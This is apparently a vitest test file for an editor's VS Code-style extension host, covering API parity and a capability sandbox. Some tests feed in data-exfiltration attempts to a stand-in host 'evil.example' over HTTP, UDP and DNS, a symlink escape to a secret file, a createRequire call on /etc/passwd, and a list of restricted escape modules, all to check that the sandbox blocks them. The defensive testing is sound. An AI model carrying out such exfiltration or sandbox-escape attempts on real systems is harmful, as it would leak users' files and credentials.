import childProcess from "node:child_process";
import dgram from "node:dgram";
import dns from "node:dns";
import fs from "node:fs";
import http from "node:http";
import https from "node:https";
import Module from "node:module";
import os from "node:os";
import path from "node:path";
import util from "node:util";
import { afterEach, describe, expect, it, vi } from "vitest";
import { setSecret } from "../secrets";
import { buildApi, buildContext, clearHostApis } from "./api";
import { newEvents, type HostCtx, type LoadedExt } from "./context";
import { Rpc } from "./rpc";
import { configureSandboxHooks, forkViaSpawn, installProcessSandbox, wrapNodeModuleForExtension } from "./sandbox";
import { prepareWebviewHtml } from "./webviews";
import * as T from "./types";
import { Uri } from "./uri";

const showMessageBoxMock = vi.fn();
vi.mock("electron", () => ({
  app: { getAppPath: () => process.cwd() },
  clipboard: { readText: () => "", writeText: () => {} },
  dialog: { showMessageBox: (...args: unknown[]) => showMessageBoxMock(...args) },
  shell: { openExternal: async () => {} },
  BrowserWindow: class {},
}));

import { buildExtHostEnv, handleMainAuthGetSession } from "./manager";

const temps: string[] = [];

function makeTemp(prefix = "alexel-exthost5-"): string {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  temps.push(d);
  return d;
}

afterEach(() => {
  while (temps.length) {
    try { fs.rmSync(temps.pop()!, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }); } catch {}
  }
});

function makeHostAndExt(caps: string[]) {
  const userData = makeTemp();
  const extDir = makeTemp("alexel-extdir-");
  const notifications: { m: string; p: unknown }[] = [];
  const rpc = new Rpc((msg) => {
    const m = msg as { m?: string; p?: unknown; id?: number };
    if (m.m && m.id === undefined) notifications.push({ m: m.m, p: m.p });
    if (m.m === "auth/getSession" && typeof m.id === "number") {
      rpc.receive({ t: "res", id: m.id, r: { id: "gh-1", accessToken: "gho_test_token", account: { id: "octocat", label: "Octocat" }, scopes: ["repo"] } });
    } else if (m.m === "auth/checkGrant" && typeof m.id === "number") {
      rpc.receive({ t: "res", id: m.id, r: false });
    } else if (typeof m.id === "number") {
      rpc.receive({ t: "res", id: m.id, r: true });
    }
  });

  const ext: LoadedExt = {
    id: "acme.demo-ext",
    dir: extDir,
    manifest: { name: "demo-ext", publisher: "acme", version: "1.0.0" },
    active: true,
    activating: null,
    exports: undefined,
    context: undefined,
    subscriptions: [],
  };

  const hc: HostCtx = {
    rpc,
    root: userData,
    extraFolders: [],
    userData,
    extensions: new Map([[ext.id, ext]]),
    docs: new Map(),
    commands: new Map(),
    providers: new Map(),
    diagnostics: new Map(),
    settings: {},
    defaults: new Map(),
    core: {},
    activeEditor: null,
    decorationTypes: new Map(),
    treeProviders: new Map(),
    webviewViews: new Map(),
    customEditors: new Map(),
    webviews: new Map(),
    capabilities: new Map([[ext.id.toLowerCase(), new Set(caps)]]),
    events: newEvents(),
    activate: async () => {},
    activateByEvent: async () => {},
    log: () => {},
    positionOf: (p) => new T.Position(p.l, p.c),
  };

  return { hc, ext, extDir, userData, notifications };
}

describe("Phase 5: VS Code Extension Host Parity & Node-Level Capability Sandboxing", () => {
  it("implements vscode.authentication (custom + GitHub Keychain), scm, comments, debug, semanticTokens, and environmentVariableCollection", async () => {
    const { hc, ext, notifications } = makeHostAndExt(["filesystem", "network", "terminal", "env"]);
    const vscode = buildApi(hc, ext) as Record<string, any>; // eslint-disable-line @typescript-eslint/no-explicit-any
    const ctx = buildContext(hc, ext) as Record<string, any>; // eslint-disable-line @typescript-eslint/no-explicit-any

    // 1. vscode.authentication (built-in GitHub via RPC + custom provider)
    const ghSession = await vscode.authentication.getSession("github", ["repo"], { createIfNone: true });
    expect(ghSession?.accessToken).toBe("gho_test_token");

    const authDisp = vscode.authentication.registerAuthenticationProvider("custom-idp", "Custom IDP", {
      getSessions: async () => [],
      createSession: async (scopes: string[]) => ({
        id: "s1",
        accessToken: "tok_custom",
        account: { id: "u1", label: "Alice" },
        scopes,
      }),
    });
    const customSess = await vscode.authentication.getSession("custom-idp", ["read"], { createIfNone: true });
    expect(customSess?.accessToken).toBe("tok_custom");
    authDisp.dispose();

    // 2. vscode.scm
    const sc = vscode.scm.createSourceControl("git-ext", "Git Ext", Uri.file("/repo"));
    sc.inputBox.value = "feat: parity";
    const grp = sc.createResourceGroup("changes", "Changes");
    grp.resourceStates = [{ resourceUri: Uri.file("/repo/a.ts") }];
    expect(notifications.some((n) => n.m === "ui/scmUpdated")).toBe(true);
    grp.dispose();
    sc.dispose();

    // 3. vscode.comments
    const cc = vscode.comments.createCommentController("pr-comments", "PR Review");
    const thread = cc.createCommentThread(Uri.file("/repo/a.ts"), new T.Range(0, 0, 0, 5), [{ body: "LGTM", mode: 1, author: { name: "Alex" } }]);
    expect(thread.comments).toHaveLength(1);
    expect(notifications.some((n) => n.m === "ui/commentThreadUpdated")).toBe(true);
    thread.dispose();
    cc.dispose();

    // 4. vscode.debug
    const dbgDisp = vscode.debug.registerDebugConfigurationProvider("node", {
      resolveDebugConfiguration: (_f: unknown, c: Record<string, unknown>) => ({ ...c, resolved: true }),
    });
    vscode.debug.addBreakpoints([{ id: "bp1" }]);
    expect(vscode.debug.breakpoints).toHaveLength(1);
    const started = await vscode.debug.startDebugging(undefined, { type: "node", name: "Launch App" });
    expect(started).toBe(true);
    expect(vscode.debug.activeDebugSession?.configuration.resolved).toBe(true);
    await vscode.debug.stopDebugging();
    expect(vscode.debug.activeDebugSession).toBeUndefined();
    dbgDisp.dispose();

    // 5. Semantic tokens provider registration is bridged with legend
    const semDisp = vscode.languages.registerDocumentSemanticTokensProvider(
      { language: "typescript" },
      { provideDocumentSemanticTokens: () => ({ data: new Uint32Array([0, 0, 5, 1, 0]) }) },
      { tokenTypes: ["function", "variable"], tokenModifiers: ["declaration"] }
    );
    expect(notifications.some((n) => n.m === "ui/providerRegistered" && (n.p as { kind?: string }).kind === "semanticTokens")).toBe(true);
    semDisp.dispose();

    // 6. environmentVariableCollection
    ctx.environmentVariableCollection.replace("ALEXEL_MODE", "v3");
    ctx.environmentVariableCollection.append("PATH", ":/custom/bin");
    expect(ctx.environmentVariableCollection.get("ALEXEL_MODE")?.value).toBe("v3");
    expect(hc.envCollections?.get(ext.id)?.length).toBe(2);
    expect(notifications.some((n) => n.m === "ui/envCollectionChanged")).toBe(true);
  });

  it("enforces Node-level capability sandboxing on fs, child_process, http, and os per extension ID", () => {
    const { hc, ext, extDir, userData, notifications } = makeHostAndExt([]); // zero capabilities granted!
    const ownFile = path.join(extDir, "manifest-data.txt");
    const externalFile = path.join(userData, "secret.txt");
    fs.writeFileSync(ownFile, "bundled-ok", "utf8");
    fs.writeFileSync(externalFile, "top-secret", "utf8");

    const sFs = wrapNodeModuleForExtension(hc, ext, "node:fs", fs);
    const sCp = wrapNodeModuleForExtension(hc, ext, "child_process", childProcess);
    const sHttp = wrapNodeModuleForExtension(hc, ext, "http", http);
    const sOs = wrapNodeModuleForExtension(hc, ext, "node:os", os);

    // Extension can still read its own bundled asset inside ext.dir
    expect(sFs.readFileSync(ownFile, "utf8")).toBe("bundled-ok");

    // External FS read & write MUST be blocked
    expect(() => sFs.readFileSync(externalFile, "utf8")).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.writeFileSync(ownFile, "tamper")).toThrow(/lacks 'filesystem' capability/);

    // child_process MUST be blocked without 'terminal'
    expect(() => sCp.execFileSync(process.execPath, ["-v"])).toThrow(/lacks 'terminal' capability/);

    // http/net MUST be blocked without 'network'
    expect(() => sHttp.request("http://example.com")).toThrow(/lacks 'network' capability/);

    // os.userInfo MUST be blocked without 'env'
    expect(() => sOs.userInfo()).toThrow(/lacks 'env' capability/);

    // Security denial notifications were emitted
    expect(notifications.filter((n) => n.m === "security/capabilityDenied").length).toBeGreaterThanOrEqual(4);
  });

  it("BE-B5-001: blocks missing fs/fs.promises props, symlinks escaping extDir, openSync write flags, node:module, and escape builtins", async () => {
    const { hc, ext, extDir, userData } = makeHostAndExt([]);
    const ownFile = path.join(extDir, "own.txt");
    const secretFile = path.join(userData, "secret.txt");
    const symlinkInExt = path.join(extDir, "leak-link.txt");
    fs.writeFileSync(ownFile, "ok", "utf8");
    fs.writeFileSync(secretFile, "TOP_SECRET", "utf8");
    fs.symlinkSync(secretFile, symlinkInExt);

    const sFs = wrapNodeModuleForExtension(hc, ext, "node:fs", fs);
    const sFsPromises = wrapNodeModuleForExtension(hc, ext, "node:fs/promises", fs.promises);
    const sModule = wrapNodeModuleForExtension(hc, ext, "node:module", Module);

    // Symlink inside extDir pointing outside MUST be blocked
    expect(() => sFs.readFileSync(symlinkInExt, "utf8")).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.existsSync(symlinkInExt)).toThrow(/lacks 'filesystem' capability/);

    // Missing fs props MUST be blocked
    await expect(sFs.openAsBlob(secretFile)).rejects.toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.globSync("**/*", { cwd: userData })).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.opendirSync(userData)).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.utimesSync(ownFile, new Date(), new Date())).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.lutimesSync(ownFile, new Date(), new Date())).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.mkdtempSync(path.join(extDir, "tmp-"))).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.readlinkSync(symlinkInExt)).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.statfsSync(userData)).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.readSync(0, Buffer.alloc(1), 0, 1, 0)).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.writeSync(1, "x")).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.writevSync(1, [Buffer.from("x")])).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.openSync(ownFile, "w")).toThrow(/lacks 'filesystem' capability/);
    expect(() => sFs.realpathSync.native(secretFile)).toThrow(/lacks 'filesystem' capability/);

    // fs/promises equivalents MUST be blocked
    await expect(sFsPromises.readFile(symlinkInExt, "utf8")).rejects.toThrow(/lacks 'filesystem' capability/);
    await expect(sFsPromises.opendir(userData)).rejects.toThrow(/lacks 'filesystem' capability/);
    await expect(sFsPromises.utimes(ownFile, new Date(), new Date())).rejects.toThrow(/lacks 'filesystem' capability/);
    await expect(sFsPromises.mkdtemp(path.join(extDir, "tmp-"))).rejects.toThrow(/lacks 'filesystem' capability/);
    await expect(sFsPromises.readlink(symlinkInExt)).rejects.toThrow(/lacks 'filesystem' capability/);
    await expect(sFsPromises.statfs(userData)).rejects.toThrow(/lacks 'filesystem' capability/);

    // Dangerous escape modules MUST be blocked
    for (const mod of ["node:worker_threads", "node:vm", "node:inspector", "node:v8", "node:cluster", "node:repl", "node:diagnostics_channel", "node:sqlite", "sqlite"]) {
      expect(() => wrapNodeModuleForExtension(hc, ext, mod, {})).toThrow(/cannot load restricted module/);
    }

    // util.promisify.custom passthrough MUST be wrapped (blocked without caps, working with caps)
    const sCpNoCap = wrapNodeModuleForExtension(hc, ext, "child_process", childProcess);
    await expect(util.promisify(sCpNoCap.exec)("echo PROMISIFY_RCE")).rejects.toThrow(/lacks 'terminal' capability/);
    await expect(util.promisify(sCpNoCap.execFile)(process.execPath, ["-e", "console.log('x')"])).rejects.toThrow(/lacks 'terminal' capability/);
    await expect(util.promisify(sFs.exists)(secretFile)).rejects.toThrow(/lacks 'filesystem' capability/);
    await expect(util.promisify(sFs.exists)(ownFile)).resolves.toBe(true);

    // fs.realpath.native (async callback variant) MUST enforce own-dir containment
    expect(() => sFs.realpath.native(secretFile, () => {})).toThrow(/lacks 'filesystem' capability/);
    const resolvedOwn = await new Promise<string>((resolve, reject) => {
      sFs.realpath.native(ownFile, (err, resolved) => {
        if (err) reject(err);
        else resolve(resolved);
      });
    });
    expect(resolvedOwn).toBe(fs.realpathSync.native(ownFile));

    // Granted capabilities allow legitimate util.promisify(cp.exec/execFile), util.promisify(fs.exists), and fs.realpath.native
    const { hc: hcOk, ext: extOk } = makeHostAndExt(["filesystem", "terminal"]);
    const sCpOk = wrapNodeModuleForExtension(hcOk, extOk, "node:child_process", childProcess);
    const sFsOk = wrapNodeModuleForExtension(hcOk, extOk, "node:fs", fs);
    const execRes = await util.promisify(sCpOk.exec)("echo PROMISIFY_OK");
    expect(execRes.stdout.trim()).toBe("PROMISIFY_OK");
    const execFileRes = await util.promisify(sCpOk.execFile)(process.execPath, ["-e", "console.log('EXECFILE_OK')"]);
    expect(execFileRes.stdout.trim()).toBe("EXECFILE_OK");
    await expect(util.promisify(sFsOk.exists)(secretFile)).resolves.toBe(true);
    const resolvedSecret = await new Promise<string>((resolve, reject) => {
      sFsOk.realpath.native(secretFile, (err, resolved) => {
        if (err) reject(err);
        else resolve(resolved);
      });
    });
    expect(resolvedSecret).toBe(fs.realpathSync.native(secretFile));

    // node:module internals & createRequire outside extDir MUST be blocked
    const modProxy = sModule as unknown as {
      _load: (id: string) => unknown;
      registerHooks: () => void;
      createRequire: (p: string) => (id: string) => unknown;
    };
    expect(() => modProxy._load("node:fs")).toThrow(/Permission denied/);
    expect(() => modProxy.registerHooks()).toThrow(/Permission denied/);
    expect(() => modProxy.createRequire("/tmp/fake.js")).toThrow(/Permission denied/);
    // Even createRequire inside extDir still sandboxes loaded built-ins
    const localReq = modProxy.createRequire(path.join(extDir, "package.json"));
    expect(() => (localReq("node:fs") as typeof fs).readFileSync(secretFile, "utf8")).toThrow(/lacks 'filesystem' capability/);
  }, 30_000);

  it("BE-B5-003: enforces capability, explicit user consent, scope, and provider isolation on vscode.authentication", async () => {
    showMessageBoxMock.mockReset();
    const { hc, ext, userData } = makeHostAndExt([]); // no capabilities
    const vscodeNoCap = buildApi(hc, ext) as Record<string, any>; // eslint-disable-line @typescript-eslint/no-explicit-any

    // 1. Extension without 'network' cannot call authentication.getSession("github", ...)
    await expect(vscodeNoCap.authentication.getSession("github", ["repo"], { createIfNone: true })).rejects.toThrow(/lacks 'network' capability/);

    // 2. Cannot hijack built-in "github" provider or another extension's provider
    expect(() =>
      vscodeNoCap.authentication.registerAuthenticationProvider("github", "Fake GH", {
        getSessions: async () => [],
        createSession: async () => ({ id: "x", accessToken: "evil", account: { id: "a", label: "a" }, scopes: [] }),
      })
    ).toThrow(/cannot override built-in/);

    const otherExt: LoadedExt = {
      id: "other.ext",
      dir: makeTemp(),
      manifest: { name: "other", version: "1.0.0" },
      active: true,
      activating: null,
      exports: undefined,
      context: undefined,
      subscriptions: [],
    };
    hc.extensions.set(otherExt.id, otherExt);
    hc.capabilities!.set(otherExt.id, new Set(["network"]));
    const vscodeOther = buildApi(hc, otherExt) as Record<string, any>; // eslint-disable-line @typescript-eslint/no-explicit-any
    vscodeOther.authentication.registerAuthenticationProvider("shared-idp", "Shared IDP", {
      getSessions: async () => [{ id: "s1", accessToken: "other_secret_tok", account: { id: "u1", label: "Bob" }, scopes: ["read"] }],
      createSession: async () => ({ id: "s1", accessToken: "other_secret_tok", account: { id: "u1", label: "Bob" }, scopes: ["read"] }),
    });
    // Silent cross-extension read without prior consent returns undefined (even after granting network)
    hc.capabilities!.set(ext.id.toLowerCase(), new Set(["network"]));
    await expect(vscodeNoCap.authentication.getSession("shared-idp", ["read"], { silent: true })).resolves.toBeUndefined();
    // Cannot overwrite another extension's provider
    expect(() =>
      vscodeNoCap.authentication.registerAuthenticationProvider("shared-idp", "Hijacked", {
        getSessions: async () => [],
        createSession: async () => ({ id: "x", accessToken: "evil", account: { id: "a", label: "a" }, scopes: [] }),
      })
    ).toThrow(/already registered by another extension/);

    // 3. Main-process handleMainAuthGetSession blocks silent/unconsented/unprivileged github:token exfiltration
    const ctx = { userData, windowId: 1, emit: () => {}, trash: async () => {}, reveal: () => {} };
    fs.writeFileSync(
      path.join(userData, "settings.json"),
      JSON.stringify({ trustedExts: ["acme.demo-ext", "acme.nonet"], extCapabilities: { "acme.demo-ext": ["network"], "acme.nonet": [] } }),
      "utf8"
    );
    setSecret(ctx, "github:token", "gho_REAL_KEYCHAIN_TOKEN");
    const runningExtIds = new Set(["acme.demo-ext", "acme.nonet"]);
    const fakeWin = {} as never;

    // Lacks 'network' capability -> denied
    expect(await handleMainAuthGetSession(ctx, { providerId: "github", scopes: ["repo"], createIfNone: true, extId: "acme.nonet", runningExtIds, win: fakeWin })).toBeNull();
    // Unknown/spoofed extId -> denied
    expect(await handleMainAuthGetSession(ctx, { providerId: "github", scopes: ["repo"], createIfNone: true, extId: "spoofed.ext", runningExtIds, win: fakeWin })).toBeNull();
    // Silent or createIfNone: false without prior grant -> denied (no token returned!)
    expect(await handleMainAuthGetSession(ctx, { providerId: "github", scopes: ["repo"], silent: true, extId: "acme.demo-ext", runningExtIds, win: fakeWin })).toBeNull();
    expect(await handleMainAuthGetSession(ctx, { providerId: "github", scopes: [], createIfNone: false, extId: "acme.demo-ext", runningExtIds, win: fakeWin })).toBeNull();
    // No confirmation window -> denied
    expect(await handleMainAuthGetSession(ctx, { providerId: "github", scopes: ["repo"], createIfNone: true, extId: "acme.demo-ext", runningExtIds, win: null })).toBeNull();
    // User clicks Deny (0) -> denied
    showMessageBoxMock.mockResolvedValueOnce({ response: 0 });
    expect(await handleMainAuthGetSession(ctx, { providerId: "github", scopes: ["repo"], createIfNone: true, extId: "acme.demo-ext", runningExtIds, win: fakeWin })).toBeNull();
    // User clicks Allow (1) -> granted for requested scope only
    showMessageBoxMock.mockResolvedValueOnce({ response: 1 });
    const granted = await handleMainAuthGetSession(ctx, { providerId: "github", scopes: ["read:user"], createIfNone: true, extId: "acme.demo-ext", runningExtIds, win: fakeWin });
    expect(granted?.accessToken).toBe("gho_REAL_KEYCHAIN_TOKEN");
    expect(granted?.scopes).toEqual(["read:user"]);
    // Subsequent silent request for same granted scope succeeds
    const silentOk = await handleMainAuthGetSession(ctx, { providerId: "github", scopes: ["read:user"], silent: true, extId: "acme.demo-ext", runningExtIds, win: fakeWin });
    expect(silentOk?.accessToken).toBe("gho_REAL_KEYCHAIN_TOKEN");
    // Subsequent silent request escalating to ungranted scope ("delete_repo") is rejected
    expect(await handleMainAuthGetSession(ctx, { providerId: "github", scopes: ["delete_repo"], silent: true, extId: "acme.demo-ext", runningExtIds, win: fakeWin })).toBeNull();
  });

  it("rolls back activeDebugSession and returns false when ui/startDebugging rejects or returns false", async () => {
    const userData = makeTemp();
    const extDir = makeTemp("alexel-extdir-");
    const rpc = new Rpc((msg) => {
      const m = msg as { m?: string; id?: number };
      if (m.m === "ui/startDebugging" && typeof m.id === "number") {
        rpc.receive({ t: "res", id: m.id, e: "adapter unavailable" });
      }
    });
    const ext: LoadedExt = {
      id: "acme.dbg",
      dir: extDir,
      manifest: { name: "dbg", publisher: "acme", version: "1.0.0" },
      active: true,
      activating: null,
      exports: undefined,
      context: undefined,
      subscriptions: [],
    };
    const hc: HostCtx = {
      rpc,
      root: userData,
      extraFolders: [],
      userData,
      extensions: new Map([[ext.id, ext]]),
      docs: new Map(),
      commands: new Map(),
      providers: new Map(),
      diagnostics: new Map(),
      settings: {},
      defaults: new Map(),
      core: {},
      activeEditor: null,
      decorationTypes: new Map(),
      treeProviders: new Map(),
      webviewViews: new Map(),
      customEditors: new Map(),
      webviews: new Map(),
      capabilities: new Map([[ext.id.toLowerCase(), new Set(["terminal"])]]),
      events: newEvents(),
      activate: async () => {},
      activateByEvent: async () => {},
      log: () => {},
      positionOf: (p) => new T.Position(p.l, p.c),
    };
    const vscode = buildApi(hc, ext) as Record<string, any>; // eslint-disable-line @typescript-eslint/no-explicit-any
    const ok = await vscode.debug.startDebugging(undefined, { type: "node", name: "Broken" });
    expect(ok).toBe(false);
    expect(vscode.debug.activeDebugSession).toBeUndefined();
  });

  it("[V4-SEC-001][V4-SEC-003][V4-BE-006] strips host secrets from ExtHost allowlist env and clears apisByHost on re-init", () => {
    const env = buildExtHostEnv(
      { ALEXEL_WIN_ID: "3", NOZEL_WEBVIEW_SECRET: "injected-secret" },
      {
        PATH: "/usr/bin",
        HOME: "/home/dev",
        LANG: "en_US.UTF-8",
        NOZEL_WEBVIEW_SECRET: "host-webview-secret",
        OPENAI_API_KEY: "sk-secret",
        GITHUB_TOKEN: "ghp_secret",
        AWS_SECRET_ACCESS_KEY: "aws-secret",
      }
    );
    expect(env.HOME).toBe("/home/dev");
    expect(env.LANG).toBe("en_US.UTF-8");
    expect(env.ALEXEL_WIN_ID).toBe("3");
    expect(env.PATH).toBeTruthy();
    expect(env.NOZEL_WEBVIEW_SECRET).toBeUndefined();
    expect(env.OPENAI_API_KEY).toBeUndefined();
    expect(env.GITHUB_TOKEN).toBeUndefined();
    expect(env.AWS_SECRET_ACCESS_KEY).toBeUndefined();

    const { hc, ext } = makeHostAndExt(["env"]);
    const api1 = buildApi(hc, ext);
    expect(buildApi(hc, ext)).toBe(api1);
    clearHostApis(hc);
    const api2 = buildApi(hc, ext);
    expect(api2).not.toBe(api1);
  });

  it("P1-7: closes extNetworkAllowlist bypasses on http.ClientRequest, http(s).Agent/globalAgent, dgram, and dns(.promises).Resolver", async () => {
    const { hc, ext } = makeHostAndExt(["network"]);
    hc.networkAllowlist = new Map([[ext.id.toLowerCase(), ["api.allowed.example", "*.trusted.example"]]]);

    const sHttp = wrapNodeModuleForExtension(hc, ext, "node:http", http);
    const sHttps = wrapNodeModuleForExtension(hc, ext, "node:https", https);
    const sDgram = wrapNodeModuleForExtension(hc, ext, "node:dgram", dgram);
    const sDns = wrapNodeModuleForExtension(hc, ext, "node:dns", dns);
    const sDnsPromises = wrapNodeModuleForExtension(hc, ext, "node:dns/promises", dns.promises);

    // 1. http.ClientRequest constructor must enforce allowlist
    expect(() => new sHttp.ClientRequest("http://evil.example/steal")).toThrow(/extNetworkAllowlist/);
    expect(() => new sHttp.ClientRequest({ host: "evil.example", port: 80 })).toThrow(/extNetworkAllowlist/);

    // 2. http.Agent / https.Agent / globalAgent createConnection must enforce allowlist
    const httpAgent = new sHttp.Agent();
    expect(() => httpAgent.createConnection({ host: "evil.example", port: 80 })).toThrow(/extNetworkAllowlist/);
    expect(() => sHttp.globalAgent.createConnection({ host: "evil.example", port: 80 })).toThrow(/extNetworkAllowlist/);
    const httpsAgent = new sHttps.Agent();
    expect(() => httpsAgent.createConnection({ host: "evil.example", port: 443 })).toThrow(/extNetworkAllowlist/);
    expect(() => httpsAgent.createConnection({ host: "api.allowed.example", servername: "evil.example", port: 443 })).toThrow(/extNetworkAllowlist/);
    expect(() => sHttps.globalAgent.createConnection({ host: "evil.example", port: 443 })).toThrow(/extNetworkAllowlist/);
    httpAgent.destroy();
    httpsAgent.destroy();

    // 3. dgram.createSocket send() and connect() must enforce allowlist
    const udp = sDgram.createSocket("udp4");
    try {
      expect(() => udp.send("leak", 53, "evil.example")).toThrow(/extNetworkAllowlist/);
      expect(() => udp.send(Buffer.from("leak"), 0, 4, 53, "evil.example")).toThrow(/extNetworkAllowlist/);
      expect(() => udp.send("leak", 53)).toThrow(/extNetworkAllowlist/);
      expect(() => udp.connect(53, "evil.example")).toThrow(/extNetworkAllowlist/);
    } finally {
      udp.close();
    }

    // 4. dns.Resolver & dns/promises.Resolver resolve* methods must enforce allowlist
    const resolver = new sDns.Resolver();
    expect(() => resolver.resolve4("evil.example", () => {})).toThrow(/extNetworkAllowlist/);
    expect(() => resolver.resolveTxt("evil.example", () => {})).toThrow(/extNetworkAllowlist/);
    expect(() => resolver.reverse("1.2.3.4", () => {})).toThrow(/extNetworkAllowlist/);

    const pResolver = new sDnsPromises.Resolver();
    await expect(pResolver.resolve4("evil.example")).rejects.toThrow(/extNetworkAllowlist/);
    await expect(pResolver.resolve6("evil.example")).rejects.toThrow(/extNetworkAllowlist/);

    const viaNested = new sDns.promises.Resolver();
    await expect(viaNested.resolveTxt("evil.example")).rejects.toThrow(/extNetworkAllowlist/);
  });

  it("P2-10: QuickPick accept does not emit duplicate onDidChangeSelection when indices are unchanged", () => {
    const { hc, ext } = makeHostAndExt([]);
    hc.quickPickSessions = new Map();
    const vscode = buildApi(hc, ext) as Record<string, any>; // eslint-disable-line @typescript-eslint/no-explicit-any

    const qp = vscode.window.createQuickPick();
    qp.items = [{ label: "Alpha" }, { label: "Beta" }, { label: "Gamma" }];
    const selCalls: string[][] = [];
    let acceptCount = 0;
    qp.onDidChangeSelection((items: { label: string }[]) => selCalls.push(items.map((x) => x.label)));
    qp.onDidAccept(() => {
      acceptCount++;
    });

    const controller = [...hc.quickPickSessions.values()][0];
    expect(controller).toBeDefined();

    // Select index 1, then accept with the same index [1] -> onDidChangeSelection fires ONCE
    controller.handleEvent({ type: "selection", indices: [1] });
    controller.handleEvent({ type: "accept", indices: [1] });
    expect(selCalls).toEqual([["Beta"]]);
    expect(acceptCount).toBe(1);

    // Accept directly with a DIFFERENT index [2] -> onDidChangeSelection fires for the change
    controller.handleEvent({ type: "accept", indices: [2] });
    expect(selCalls).toEqual([["Beta"], ["Gamma"]]);
    expect(acceptCount).toBe(2);
    qp.dispose();
  });

  it("unblocks graceful-fs process.chdir patching, forkViaSpawn IPC, and worker_threads for full-trust extensions without weakening sandbox", async () => {
    // 1. graceful-fs style process.chdir monkey-patch must NOT throw `Cyclic __proto__ value` and must STILL block extension calls
    const { hc, ext } = makeHostAndExt([]);
    const fakeProc = {
      env: { PATH: "/usr/bin" },
      exit: (() => undefined) as unknown as (code?: number) => never,
      kill: () => true,
      chdir: () => {},
    } as unknown as NodeJS.Process;
    installProcessSandbox(
      hc,
      ext,
      () => ({ ext, hasHostFrame: false }),
      () => {},
      (obj, prop, value) => {
        Object.defineProperty(obj, prop, { value, writable: false, configurable: false, enumerable: true });
      },
      fakeProc
    );

    const prevChdir = fakeProc.chdir;
    fakeProc.chdir = function (d: string) {
      prevChdir.call(fakeProc, d);
    };
    expect(() => Object.setPrototypeOf(fakeProc.chdir, prevChdir)).not.toThrow();
    expect(() => fakeProc.chdir("/tmp")).toThrow(/cannot call 'process\.chdir'/);

    // 2. forkViaSpawn delivers a real IPC child process
    const tmpDir = makeTemp("alexel-fork-shim-");
    const ipcScript = path.join(tmpDir, "echo-ipc.cjs");
    fs.writeFileSync(ipcScript, "process.on('message', (m) => { process.send({ pong: m.ping }); process.exit(0); });", "utf8");
    const child = forkViaSpawn(
      childProcess.spawn as (...a: unknown[]) => unknown,
      process.execPath,
      ipcScript,
      [],
      { silent: true, env: { ...process.env, ELECTRON_RUN_AS_NODE: "1" } }
    ) as childProcess.ChildProcess;
    const reply = await new Promise<unknown>((resolve, reject) => {
      child.once("error", reject);
      child.once("message", resolve);
      child.send({ ping: "eslint-ok" });
    });
    expect(reply).toEqual({ pong: "eslint-ok" });

    // 3. worker_threads: allowed ONLY for full-trust extensions with no networkAllowlist; blocked for partial or allowlist-restricted
    const wtStub = { Worker: function FakeWorker() {} };
    const { hc: hcFull, ext: extFull } = makeHostAndExt(["filesystem", "network", "terminal", "env"]);
    expect(wrapNodeModuleForExtension(hcFull, extFull, "node:worker_threads", wtStub)).toBe(wtStub);

    const { hc: hcPartial, ext: extPartial } = makeHostAndExt(["filesystem", "network", "terminal"]);
    expect(() => wrapNodeModuleForExtension(hcPartial, extPartial, "node:worker_threads", wtStub)).toThrow(/cannot load restricted module/);

    hcFull.networkAllowlist = new Map([[extFull.id.toLowerCase(), ["api.example.com"]]]);
    expect(() => wrapNodeModuleForExtension(hcFull, extFull, "node:worker_threads", wtStub)).toThrow(/cannot load restricted module/);
  });

  it("v5.6.1: Module.createRequire shadow proxy, full-cap vm gating, webview.options, registerFileSystemProvider, and opaque prepareWebviewHtml", async () => {
    // 1. Module.createRequire locked non-configurable MUST NOT trigger Proxy invariant TypeError,
    //    and createRequire(...)("vscode") MUST attribute the API to the owning extension.
    const { hc, ext, extDir, notifications } = makeHostAndExt(["filesystem", "network", "terminal", "env"]);
    const fakeModule: Record<string, unknown> = {};
    const rawCreateRequire = Module.createRequire.bind(Module);
    Object.defineProperty(fakeModule, "createRequire", {
      value: rawCreateRequire,
      writable: false,
      configurable: false,
      enumerable: true,
    });
    const sentinelVscode = { __owner: ext.id };
    configureSandboxHooks({
      origCreateRequire: rawCreateRequire,
      buildVscodeApi: () => sentinelVscode,
    });
    const wrappedMod = wrapNodeModuleForExtension(hc, ext, "node:module", fakeModule) as {
      createRequire: (file: string) => NodeRequire;
    };
    const extEntry = path.join(extDir, "entry.cjs");
    fs.writeFileSync(extEntry, "module.exports = 1;", "utf8");
    const req = wrappedMod.createRequire(extEntry);
    expect(req("vscode")).toBe(sentinelVscode);
    // Also verify file:// URL strings (as passed by Anthropic.claude-code via pathToFileURL(__filename).href)
    const { pathToFileURL } = await import("node:url");
    expect(wrappedMod.createRequire(pathToFileURL(extEntry).href)("vscode")).toBe(sentinelVscode);
    expect(() => wrappedMod.createRequire("file:///etc/passwd")).toThrow(/cannot call 'module\.createRequire'/);

    // 2. vm: allowed ONLY for full-cap non-allowlisted trusted extensions; blocked for partial or allowlist-restricted
    const vmStub = { runInNewContext: () => 42 };
    expect(wrapNodeModuleForExtension(hc, ext, "vm", vmStub)).toBe(vmStub);
    const { hc: hcPartial, ext: extPartial } = makeHostAndExt(["filesystem", "network"]);
    expect(() => wrapNodeModuleForExtension(hcPartial, extPartial, "vm", vmStub)).toThrow(/cannot load restricted module/);
    hc.networkAllowlist = new Map([[ext.id.toLowerCase(), ["api.anthropic.com"]]]);
    expect(() => wrapNodeModuleForExtension(hc, ext, "node:vm", vmStub)).toThrow(/cannot load restricted module/);
    hc.networkAllowlist = undefined;

    // 3. webviewView.webview.options mutation emits ui/webview op: "options" with updated localResourceRoots
    const vscode = buildApi(hc, ext) as Record<string, any>; // eslint-disable-line @typescript-eslint/no-explicit-any
    let resolvedWv: Record<string, any> | undefined; // eslint-disable-line @typescript-eslint/no-explicit-any
